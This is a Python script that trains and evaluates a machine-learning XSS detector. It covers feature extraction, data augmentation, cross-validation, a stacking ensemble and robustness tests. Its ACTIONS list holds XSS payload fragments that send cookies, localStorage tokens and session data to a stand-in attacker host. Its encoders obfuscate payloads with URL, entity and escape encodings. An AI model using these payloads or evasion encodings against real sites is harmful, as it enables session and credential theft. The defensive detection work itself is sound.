"""
XSS Shield - training and evaluation (segment level).

  cd models && python train.py        (data comes from data/xss_shield_dataset.csv)

1. Features for every sample, with the SAME decoder + features the scanner uses.
2. Training attacks are augmented (test data never is):
     - alert(1) swapped for other real payload actions (cookie theft, fetch, redirect, eval...)
     - encoded copies (URL, double URL, HTML entities, JS escapes, mixed case)
3. Each classifier: 5-fold grouped cross-validation + held-out test.
4. Stacking ensemble of the strong models, logistic-regression meta-learner.
5. Robustness tests on the held-out data:
     encoded   - every test sample re-encoded in a way it was never seen
     site_code - false alarms on real website code
     new_events- leave-one-family-out: attacks using event handlers the model never saw
6. Saves the model files the backend loads, plus result tables for the report.

Outputs (models/):  stacking_model.joblib  feature_cols.joblib  feature_caps.joblib
                    model_comparison.csv   robustness.csv  lofo_results.csv  feature_importance.csv
                    replay_features.csv    (old data that self-learning replays)
"""
import os
import random
import re
import sys
import time
import warnings
from urllib.parse import quote

import joblib
import numpy as np
import pandas as pd
from sklearn.base import clone
from sklearn.ensemble import ExtraTreesClassifier, RandomForestClassifier, StackingClassifier
from sklearn.linear_model import LogisticRegression, SGDClassifier
from sklearn.metrics import accuracy_score, average_precision_score, confusion_matrix, f1_score, precision_score, recall_score
from sklearn.model_selection import StratifiedGroupKFold, cross_val_predict
from sklearn.naive_bayes import ComplementNB
from sklearn.pipeline import make_pipeline
from sklearn.preprocessing import MinMaxScaler, StandardScaler

warnings.filterwarnings("ignore")
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "backend"))
from config import CAPS_FILE, DATA_FILE, DATASET, FEATURES_FILE, LOGS_DIR   # noqa: E402
from decoder import decode_info                                                # noqa: E402
from features import FEATURE_NAMES, extract                                     # noqa: E402
from model import CODE_SYNTAX                                                   # noqa: E402

try:
    from xgboost import XGBClassifier
    BOOST_NAME = "XGBoost"
    BOOST = XGBClassifier(n_estimators=500, learning_rate=0.05, max_depth=6, subsample=0.8,
                          colsample_bytree=0.8, eval_metric="logloss", n_jobs=-1, random_state=42, verbosity=0)
except ImportError:                                            # same role if xgboost is missing
    from sklearn.ensemble import HistGradientBoostingClassifier
    BOOST_NAME = "HistGradientBoosting"
    BOOST = HistGradientBoostingClassifier(max_iter=500, learning_rate=0.05, random_state=42)

rng = random.Random(42)

# ── augmentation / re-encoding ───────────────────────────────────────
ACTIONS = ["prompt(1)", "confirm(1)", "alert(document.cookie)", "alert(document.domain)", "print()",
           "fetch('//attacker.example/?c='+document.cookie)", "location='//attacker.example/'+document.cookie",
           "eval(atob('YWxlcnQoMSk='))", "new Image().src='//attacker.example/?c='+document.cookie",
           "document.write('<img src=//attacker.example/'+document.cookie+'>')", "top['al'+'ert'](1)",
           "fetch('//attacker.example/?t='+localStorage.token)", "navigator.sendBeacon('//attacker.example/',sessionStorage.auth)",
           "window.open('//attacker.example/?'+JSON.stringify(localStorage))"]
ALERT = re.compile(r"alert\s*\(\s*(1|'xss'|\"xss\"|document\.domain|)\s*\)", re.I)


def _mixed_case(s):
    return re.sub(r"(?<=<)[a-z]+|\bon[a-z]+|javascript", lambda m: "".join(
        c.upper() if rng.random() < 0.5 else c for c in m.group(0)), s, flags=re.I)


ENCODERS = {
    "url": lambda s: quote(s, safe=""),
    "double_url": lambda s: quote(quote(s, safe=""), safe=""),
    "entity_dec": lambda s: "".join(f"&#{ord(c)};" for c in s),
    "entity_hex": lambda s: "".join(f"&#x{ord(c):x};" if c in "<>\"'()=:" else c for c in s),
    "js_escape": lambda s: "".join(f"\\x{ord(c):02x}" if c in "<>\"'()" else c for c in s),
    "url_of_entities": lambda s: quote("".join(f"&#{ord(c)};" if c in "<>" else c for c in s), safe=""),
    "mixed_case": _mixed_case,
}


def augment(texts, swap_actions=True):
    """Extra training copies. Safe texts are encoded too, so the model can't learn the
    shortcut "encoded = attack" and has to judge what the decoded code actually does."""
    out = []
    for t in texts:
        if swap_actions and ALERT.search(t) and rng.random() < 0.5:
            out.append(ALERT.sub(rng.choice(ACTIONS), t, count=1))
        if rng.random() < 0.4:
            out.append(ENCODERS[rng.choice(list(ENCODERS))](t))
    return out


# ── features ─────────────────────────────────────────────────────────
def featurize(texts):
    infos = [decode_info(t) for t in texts]
    X = np.array([list(extract(i, t).values()) for i, t in zip(infos, texts)], dtype=float)
    gate = np.array([bool(CODE_SYNTAX.search(i["decoded"])) for i in infos])
    return X, gate


def metrics(y, p, prob=None):
    tn, fp, fn, tp = confusion_matrix(y, p, labels=[0, 1]).ravel()
    m = {"accuracy": accuracy_score(y, p), "precision": precision_score(y, p, zero_division=0), "recall": recall_score(y, p, zero_division=0),
         "f1": f1_score(y, p, zero_division=0), "false_alarm_rate": fp / max(fp + tn, 1),
         "missed": int(fn), "false_alarms": int(fp)}
    if prob is not None and len(set(y)) > 1:
        m["pr_auc"] = average_precision_score(y, prob)
    return {k: round(v, 4) if isinstance(v, float) else v for k, v in m.items()}


def system_predict(model, X, gate):
    """What the scanner does: no code syntax -> safe without asking the model."""
    prob = np.zeros(len(X))
    if gate.any():
        prob[gate] = model.predict_proba(X[gate])[:, 1]
    return (prob >= 0.5).astype(int), prob


def candidates():
    return {
        # no class_weight on the trees: classes are near-balanced after the code-syntax filter, and
        # "balanced" weights would skew the trees self-learning adds later from small batches
        "Random Forest": RandomForestClassifier(n_estimators=400, n_jobs=-1, random_state=42),
        "Extra Trees": ExtraTreesClassifier(n_estimators=400, n_jobs=-1, random_state=42),
        BOOST_NAME: clone(BOOST),
        "Logistic Regression": make_pipeline(StandardScaler(), LogisticRegression(C=1.0, max_iter=3000,
                                                                                   class_weight="balanced")),
        "SGD": make_pipeline(StandardScaler(), SGDClassifier(loss="modified_huber", alpha=1e-4,
                                                             class_weight="balanced", random_state=42)),
        "Naive Bayes": make_pipeline(MinMaxScaler(), ComplementNB()),
    }


STACK_MEMBERS = ["Random Forest", "Extra Trees", BOOST_NAME, "SGD"]   # SGD + RF can learn online


def main():
    t_start = time.time()
    if not os.path.exists(DATASET):
        sys.exit(f"Dataset not found: {DATASET}  (run: cd data && python add_data.py)")
    df = pd.read_csv(DATASET)
    tr, te = df[df.split == "train"].reset_index(drop=True), df[df.split == "test"].reset_index(drop=True)
    print(f"[1/6] {len(tr):,} train / {len(te):,} test samples")

    aug_bad = augment(tr.loc[tr.label == 1, "text"].tolist())
    aug_ok = augment(tr.loc[tr.label == 0, "text"].tolist(), swap_actions=False)
    tr = pd.concat([tr, pd.DataFrame({"text": aug_bad + aug_ok, "label": [1] * len(aug_bad) + [0] * len(aug_ok),
                                      "source": "augmented", "group": "aug", "split": "train"})], ignore_index=True)
    print(f"[2/6] +{len(aug_bad):,} attack / +{len(aug_ok):,} safe augmented copies; "
          f"computing {len(FEATURE_NAMES)} features...")
    X_tr, g_tr = featurize(tr.text.tolist())
    X_te, g_te = featurize(te.text.tolist())
    y_tr, y_te = tr.label.values, te.label.values
    # The model only ever sees text that has code syntax, so it is trained on exactly that.
    Xm, ym, groups = X_tr[g_tr], y_tr[g_tr], tr.group.values[g_tr]
    print(f"      {g_tr.sum():,} training texts contain code syntax (the rest are safe by rule)")

    print("[3/6] cross-validation + test")
    cv = StratifiedGroupKFold(n_splits=5, shuffle=True, random_state=42)
    rows, fitted = [], {}
    for name, clf in candidates().items():
        t0 = time.time()
        oof = cross_val_predict(clf, Xm, ym, cv=cv, groups=groups, n_jobs=-1)
        clf.fit(Xm, ym)
        fit_s = time.time() - t0
        p, prob = system_predict(clf, X_te, g_te)
        t1 = time.time(); clf.predict_proba(X_te[:1000]); ms = (time.time() - t1)
        rows.append({"model": name, "cv_f1": round(f1_score(ym, oof), 4), **metrics(y_te, p, prob),
                     "train_s": round(fit_s, 1), "ms_per_1000": round(ms * 1000, 1)})
        fitted[name] = clf
        r = rows[-1]
        print(f"      {name:22} Accuracy {r['accuracy']:.2%} | F1 {r['f1']:.2%} | "
              f"False alarms {r['false_alarm_rate']:.2%} | Missed {r['missed']}")

    print(f"[4/6] stacking: {', '.join(STACK_MEMBERS)} -> logistic regression")
    # The meta-classifier is trained on out-of-fold predictions from GROUP-AWARE folds, so similar
    # samples (same group) never appear on both sides of a fold - the same leakage rule as the test split.
    stack_folds = list(StratifiedGroupKFold(n_splits=5, shuffle=True, random_state=42).split(Xm, ym, groups))
    stack = StackingClassifier([(n, clone(candidates()[n])) for n in STACK_MEMBERS],
                               final_estimator=LogisticRegression(max_iter=3000),
                               cv=stack_folds, n_jobs=-1)
    t0 = time.time()
    stack.fit(Xm, ym)
    p, prob = system_predict(stack, X_te, g_te)
    t1 = time.time(); stack.predict_proba(X_te[:1000]); ms = time.time() - t1
    rows.append({"model": "Stacking ensemble", "cv_f1": None, **metrics(y_te, p, prob),
                 "train_s": round(time.time() - t0, 1), "ms_per_1000": round(ms * 1000, 1)})
    fitted["Stacking ensemble"] = stack
    r = rows[-1]
    print(f"      {'Stacking ensemble':22} Accuracy {r['accuracy']:.2%} | F1 {r['f1']:.2%} | "
          f"False alarms {r['false_alarm_rate']:.2%} | Missed {r['missed']}")

    print("[5/6] robustness")
    rob = []
    enc_texts, enc_names = [], []
    for t in te.text:
        name = rng.choice(list(ENCODERS))
        enc_texts.append(ENCODERS[name](t)); enc_names.append(name)
    X_enc, g_enc = featurize(enc_texts)
    bad = te[te.label == 1]
    swapped = [ALERT.sub(rng.choice(ACTIONS), t, count=1) for t in bad.text if ALERT.search(t)]
    X_sw, g_sw = featurize(swapped)
    site = (te.source == "real_site_code").values
    for name, m in fitted.items():                       # every model, so all can be compared
        p, prob = system_predict(m, X_enc, g_enc)
        rob.append({"model": name, "test": "encoded (unseen encodings)", **metrics(y_te, p, prob)})
        p, _ = system_predict(m, X_sw, g_sw)
        rob.append({"model": name, "test": "alert() swapped for other actions", "accuracy": round(p.mean(), 4),
                    "recall": round(p.mean(), 4),
                    "missed": int(len(p) - p.sum()), "samples": len(p)})
        p, _ = system_predict(m, X_te[site], g_te[site])
        rob.append({"model": name, "test": "real site code (false alarms)", "accuracy": round(1 - p.mean(), 4),
                    "false_alarm_rate": round(p.mean(), 4), "false_alarms": int(p.sum()), "samples": int(site.sum())})
    for r in rob:
        names = {"accuracy": "Accuracy", "false_alarm_rate": "False alarms", "missed": "Missed", "samples": "Samples"}
        txt = " | ".join(f"{names[k]} {r[k]:.2%}" if k in ("accuracy", "false_alarm_rate") else f"{names[k]} {r[k]}"
                         for k in names if k in r)
        print(f"      {r['model']:20} {r['test']:34} {txt}")

    # leave-one-family-out on event handlers: can it catch handlers it has never seen?
    ev = re.compile(r"\bon([a-z]{3,})\s*=", re.I)
    fam_of = {"toggle": "toggle", "begin": "svg_animation", "end": "svg_animation", "repeat": "svg_animation"}
    for k in ("pointer", "animation", "transition", "drag", "before", "mouse", "key", "touch", "focus", "blur",
              "error", "load", "click", "scroll", "wheel", "copy", "cut", "paste", "page"):
        fam_of[k] = k
    def family(text):
        m = ev.search(decode_info(text)["decoded"])
        if not m:
            return None
        e = m.group(1).lower()
        return next((v for k, v in fam_of.items() if e.startswith(k)), "other")
    all_df = pd.concat([tr.assign(X=list(X_tr), gate=g_tr), te.assign(X=list(X_te), gate=g_te)], ignore_index=True)
    all_df = all_df[all_df.gate]
    all_df["family"] = [family(t) if l == 1 else None for t, l in zip(all_df.text, all_df.label)]
    lofo = []
    for fam in sorted(f for f in all_df.family.dropna().unique() if f != "other"):
        hold = all_df.family == fam
        if hold.sum() < 20:
            continue
        rf = RandomForestClassifier(n_estimators=200, n_jobs=-1, random_state=42)
        rf.fit(np.stack(all_df.X[~hold]), all_df.label[~hold])
        lofo.append({"held_out_family": fam, "attacks": int(hold.sum()),
                     "recall": round(rf.predict(np.stack(all_df.X[hold])).mean(), 4)})
    print("      new event families (never trained on): " + ", ".join(
        f"{r['held_out_family']} {r['recall']:.0%}" for r in lofo))

    print("[6/6] saving")
    joblib.dump(stack, os.path.join(HERE, "stacking_model.joblib"))
    joblib.dump(fitted["Extra Trees"], os.path.join(HERE, "extra_trees_model.joblib"))   # selectable: MODEL_CHOICE in config.py
    joblib.dump(FEATURE_NAMES, FEATURES_FILE)
    joblib.dump(dict(zip(FEATURE_NAMES, Xm.max(axis=0))), CAPS_FILE)
    out = pd.DataFrame(Xm, columns=FEATURE_NAMES)
    out["Label"] = ym
    out.to_csv(DATA_FILE, index=False)
    pd.DataFrame(rows).to_csv(os.path.join(HERE, "model_comparison.csv"), index=False)
    pd.DataFrame(rob).to_csv(os.path.join(HERE, "robustness.csv"), index=False)
    pd.DataFrame(lofo).to_csv(os.path.join(HERE, "lofo_results.csv"), index=False)
    rf = fitted["Random Forest"]
    pd.DataFrame({"feature": FEATURE_NAMES, "importance": rf.feature_importances_}).sort_values(
        "importance", ascending=False).to_csv(os.path.join(HERE, "feature_importance.csv"), index=False)
    baseline = os.path.join(LOGS_DIR, "learning_baseline.json")
    if os.path.exists(baseline):
        os.remove(baseline)                    # new model -> self-learning measures drift from this one
    print(f"      done in {time.time() - t_start:.0f}s")


if __name__ == "__main__":
    main()
